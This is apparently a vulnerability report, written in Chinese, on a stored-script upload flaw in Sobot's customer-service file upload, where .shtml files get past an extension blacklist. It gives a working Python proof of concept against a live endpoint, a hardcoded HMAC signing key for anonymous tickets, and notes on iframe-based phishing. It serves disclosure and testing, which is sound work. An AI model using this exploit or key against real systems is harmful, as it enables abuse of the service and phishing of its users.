## 判据
- 上传响应 200 且返回 img-sg.sobot.io/{sysNum}/console/wsRes/ticket/{date}/{32hex}/{rand}_{ms}.shtml
- 同载荷 .shtm/.xht 等对照交付为 text/plain 不执行；.html 被黑名单拒绝 → 证明是扩展名黑名单缺口
- 证伪条件：响应出现 CSP / X-Content-Type-Options: nosniff / Content-Disposition: attachment，或浏览器不执行脚本

## 最小复现（python requests，无 Cookie）
```python
import hashlib, requests
SYS="<sysNum>"; email="you@example.com"
uid=hashlib.md5((SYS+email).encode()).hexdigest()
html=b"<html><body><b id='mk'>MK</b><script>document.title='MRK';</script></body></html>"
r=requests.post("https://sg.sobot.com/ws-service/fileUploadForPostMsgBypc/v2",
  headers={"Bno":SYS,"sysnum":SYS,"uid":uid,"source":"4","language":"en-US"},
  data={"type":"ticket","pid":SYS,"uid":uid},
  files={"file":("poc.shtml",html,"image/png")},timeout=45)
print(r.text)  # {"fileName":...,"url":"https://img-sg.sobot.io/..."}
```

## 匿名工单投递签名
visitorSign = HMAC-SHA256(key="sobot*&^%$#@!", msg=path + concat(sorted(params).values) + timestamp) 的 hex。
path 为接口路径（如 /chat-web/data/postMsgV2.action），timestamp 为毫秒。

## 实测边界
- 执行上下文 origin=img-sg.sobot.io，document.cookie 空、localStorage/sessionStorage 空
- img-sg.sobot.io(sobot.io) 与 sg.sobot.com(sobot.com) 不同可注册域，cookie 不共享
- 控制台宿主不代理对象：同路径回 SPA index(200,4362B)，/ws-service/console/... 与 fileDownload 均 401
- filename 中 ../、..%2F 原样回显但 URL 仍为服务端随机 key，不能控制落点
- 未设 X-Frame-Options，可被 iframe 嵌入（品牌域钓鱼面）